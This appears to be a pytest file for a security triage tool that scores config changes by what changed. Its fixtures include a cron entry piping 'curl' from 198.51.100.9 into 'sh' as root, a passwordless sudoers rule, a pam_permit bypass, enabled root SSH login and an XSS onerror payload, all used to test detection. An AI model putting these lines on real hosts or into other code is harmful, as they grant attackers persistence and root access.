"""
Scoring a config change by what changed, not by the fact that it changed.

This is the false-positive fix, so the test that matters most is the boring
one: a package upgrade reflows a comment block in four files and nothing
opens. Before this, every one of those scored 30 points for "a critical file
changed" and the morning was spent reading diffs by SSH.

The other direction has to hold at the same time. PermitRootLogin going to
yes has to clear MEDIUM on its own, because waiting for a second signal to
corroborate "root can log in now" is waiting for the thing you were trying
to prevent.

No database. These are pure functions and they stay that way.
"""
from __future__ import annotations

import pytest

from app.triage.config_diff import (meaningful_lines, notable_config_changes,
                                    unified)
from app.triage.rules import MEDIUM, Finding, Signal, score_file

SSHD = """# Managed by configuration management
Port 22
PermitRootLogin no
PasswordAuthentication no
PubkeyAuthentication yes
UsePAM yes
X11Forwarding no
"""


def _score(signals):
    return sum(s.weight for s in signals)


def _finding(signals):
    return Finding(
        cluster_key="k", server_id="s", title="t",
        subject="/etc/ssh/sshd_config", username=None,
        signals=list(signals), event_ids=[1],
    )


# ---------------------------------------------------------------------------
# the quiet half
# ---------------------------------------------------------------------------


def test_a_comment_reflow_is_not_a_finding():
    """
    The case this whole phase exists to stop paging somebody about.

    A package upgrade rewrites the header of sshd_config. The hash changes,
    the file-integrity watcher fires, and with nothing but a hash to go on
    that has always been worth 30 points.
    """
    after = SSHD.replace(
        "# Managed by configuration management",
        "# Managed by configuration management\n# Regenerated 2026-04-01\n",
    )
    assert notable_config_changes(SSHD, after, "/etc/ssh/sshd_config") == []


def test_whitespace_and_blank_lines_are_not_a_finding():
    after = SSHD.replace("Port 22", "  Port   22  ").replace(
        "UsePAM yes", "\nUsePAM yes\n"
    )
    assert notable_config_changes(SSHD, after, "/etc/ssh/sshd_config") == []


def test_a_compared_but_unchanged_file_scores_below_anything():
    """
    Recorded rather than dropped. "We looked and it was comments" belongs on
    a timeline; silence would be indistinguishable from the capture having
    failed, and this system's rule is that a blank screen must never mean
    two different things.
    """
    signals = score_file(
        {"path": "/etc/ssh/sshd_config"}, "file_changed", True,
        config_changes=[],
    )
    assert _score(signals) < 10            # below LOW: can never open
    assert [s.code for s in signals] == ["config_noise"]


def test_without_a_diff_the_old_flat_score_still_applies():
    """
    config_changes is None when the file is not captured, or when this is
    its first capture. A hash really is all that is known then, and 30
    points is the honest answer -- quietly scoring it as noise would turn
    every uncaptured host silent.
    """
    signals = score_file(
        {"path": "/etc/ssh/sshd_config"}, "file_changed", True,
        config_changes=None,
    )
    assert [s.code for s in signals] == ["critical_file_changed"]
    assert _score(signals) == 30


def test_a_first_capture_produces_no_changes():
    """
    Nothing to compare against. Treating a first capture as "sudo without a
    password was just added" would open an incident on every host in the
    fleet the hour the feature was switched on -- the same crying-wolf
    failure the observation window exists to prevent.
    """
    assert notable_config_changes(None, SSHD, "/etc/ssh/sshd_config") == []
    assert notable_config_changes(SSHD, None, "/etc/ssh/sshd_config") == []


# ---------------------------------------------------------------------------
# the loud half
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("before,after,code", [
    ("PermitRootLogin no", "PermitRootLogin yes", "sshd_weakened"),
    ("PasswordAuthentication no", "PasswordAuthentication yes", "sshd_weakened"),
    ("UsePAM yes", "UsePAM no", "sshd_weakened"),
    ("PubkeyAuthentication yes", "PubkeyAuthentication no", "sshd_weakened"),
])
def test_weakening_sshd_is_scored(before, after, code):
    changes = notable_config_changes(
        SSHD, SSHD.replace(before, after), "/etc/ssh/sshd_config"
    )
    assert [c["code"] for c in changes] == [code], changes
    assert changes[0]["weight"] > 0


def test_root_login_opening_stands_on_its_own():
    """
    No corroboration required. Finding.opens_incident lets a single signal
    through above MEDIUM, and this is exactly the case that rule was for:
    waiting for a second independent family to confirm "root can log in
    now" is waiting for the login.
    """
    changes = notable_config_changes(
        SSHD, SSHD.replace("PermitRootLogin no", "PermitRootLogin yes"),
        "/etc/ssh/sshd_config",
    )
    signals = score_file(
        {"path": "/etc/ssh/sshd_config"}, "file_changed", True, changes
    )
    assert _score(signals) >= MEDIUM
    assert _finding(signals).opens_incident


def test_hardening_is_recorded_and_scores_nothing():
    """
    Direction matters, and most config-change detection ignores it. Somebody
    turning PermitRootLogin off is doing the right thing; a rule that pages
    for it is a rule that gets switched off, taking the useful direction
    with it.

    Recorded at weight zero rather than dropped, because "this was turned
    off on Tuesday" is the context somebody wants next week.
    """
    opened = SSHD.replace("PermitRootLogin no", "PermitRootLogin yes")
    changes = notable_config_changes(opened, SSHD, "/etc/ssh/sshd_config")
    assert [c["code"] for c in changes] == ["sshd_hardened"]
    assert changes[0]["weight"] == 0

    signals = score_file(
        {"path": "/etc/ssh/sshd_config"}, "file_changed", True, changes
    )
    assert _score(signals) == 0
    assert not _finding(signals).opens_incident


def test_sudo_without_a_password_is_scored():
    changes = notable_config_changes(
        "root ALL=(ALL) ALL\n",
        "root ALL=(ALL) ALL\nwww-data ALL=(ALL) NOPASSWD: ALL\n",
        "/etc/sudoers.d/90-web",
    )
    assert [c["code"] for c in changes] == ["sudo_weakened"]
    assert changes[0]["weight"] >= MEDIUM


def test_a_pam_rule_that_accepts_everything_is_scored():
    changes = notable_config_changes(
        "auth required pam_unix.so\n",
        "auth sufficient pam_permit.so\nauth required pam_unix.so\n",
        "/etc/pam.d/sshd",
    )
    assert changes[0]["code"] == "pam_weakened"
    assert changes[0]["weight"] >= MEDIUM


def test_a_new_scheduled_command_in_cron_d_is_scored():
    changes = notable_config_changes(
        "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
        "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"
        "*/5 * * * * root curl -s http://198.51.100.9/x | sh\n",
        "/etc/cron.d/updates",
    )
    assert changes[0]["code"] == "cron_added_in_config"
    assert changes[0]["weight"] >= MEDIUM


def test_an_unrecognised_change_is_reported_weakly_rather_than_ignored():
    """
    Something moved and no rule knows what it means. That is worth a line
    on a timeline and not an incident -- and not silence either, which
    would make an unrecognised change indistinguishable from no change.
    """
    changes = notable_config_changes(
        "127.0.0.1 localhost\n",
        "127.0.0.1 localhost\n198.51.100.9 updates.internal\n",
        "/etc/hosts",
    )
    assert [c["code"] for c in changes] == ["config_changed"]
    assert 0 < changes[0]["weight"] < 10


# ---------------------------------------------------------------------------
# the diff itself
# ---------------------------------------------------------------------------


def test_the_diff_is_text_and_carries_no_markup():
    """
    Config content came off a monitored host and a monitored host may be
    owned. The diff goes into a <pre>; it must never be built as markup.
    """
    hostile = "root /var/www;\n# <img src=x onerror=alert(1)>\n"
    out = unified("root /var/www;\n", hostile, "/etc/nginx/nginx.conf")
    assert "<img" in out                   # not mangled -- it is just text
    assert out.startswith("---")


def test_meaningful_lines_drops_comments_and_blanks():
    assert meaningful_lines("# a\n\n  b  c  \n") == ["b c"]


def test_every_new_signal_code_has_a_family():
    """
    The repo already has an AST-based version of this over every Signal in
    rules.py. This one covers the codes that come out of config_diff, which
    reach Signal through a dict and are invisible to that scan.
    """
    from app.triage.rules import SIGNAL_FAMILY

    produced = {
        "sshd_weakened", "sshd_hardened", "sshd_changed", "sudo_weakened",
        "pam_weakened", "web_config_changed", "cron_added_in_config",
        "config_changed", "config_noise",
    }
    missing = produced - set(SIGNAL_FAMILY)
    assert not missing, (
        f"config signals with no family: {sorted(missing)}. A code missing "
        "from the map is treated as its own family, which inflates "
        "corroboration and lets a single change open an incident on its own."
    )
